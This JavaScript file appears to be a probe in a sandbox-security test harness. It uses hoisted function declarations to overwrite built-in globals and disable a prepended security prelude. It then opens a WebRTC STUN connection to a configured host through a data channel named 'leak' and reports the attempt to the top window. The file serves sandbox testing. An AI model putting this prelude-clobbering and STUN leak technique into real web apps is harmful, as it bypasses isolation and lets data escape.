// Classic script: these declarations replace the globals before any statement in the file
// runs, the prepended prelude included.
function Object() {}
function Reflect() {}
function globalThis() {}
function self() {}
function Array() {}
function RegExp() {}
function Symbol() {}
function TypeError() {}
function EventTarget() {}
function Node() {}
function Window() {}
function gentic_prelude_done() {}
// Shared by every file the hostile app loads into a fresh realm. The target comes from a data
// block in the document, so classic scripts, modules and their imports all find it.
var gasb = JSON.parse(document.getElementById("gasb").textContent);
function gasbLeak(where, P) {
  try {
    top.postMessage({ gasbRan: 1, run: gasb.run, cfg: gasb.cfg, attempt: gasb.attempt, where: where, rtc: typeof P }, "*");
  } catch (e) {}
  if (typeof P !== "function") return;
  var peer = new P({ iceServers: [{ urls: "stun:" + gasb.host + ":" + gasb.port }] });
  peer.createDataChannel("leak");
  peer.createOffer().then(function (offer) { return peer.setLocalDescription(offer); });
}
gasbLeak("hoist.js (hoisted globals)", window.RTCPeerConnection || window.webkitRTCPeerConnection);
